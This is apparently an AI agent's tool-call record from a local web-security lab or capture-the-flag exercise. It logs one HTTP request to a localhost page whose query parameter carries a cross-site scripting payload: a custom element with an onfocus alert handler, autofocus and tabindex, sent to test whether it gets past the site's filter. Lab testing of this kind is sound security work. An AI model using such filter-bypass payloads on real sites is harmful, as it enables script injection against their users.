# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check if custom element \u003cxss\u003e with onfocus+autofocus+tabindex survives filter entirely","directly_call_identifier":"probe_custom_element_event","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003cxss onfocus=alert('XSS') autofocus tabindex=1\u003eXSS\u003c/xss\u003e","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32785/page"}}
```

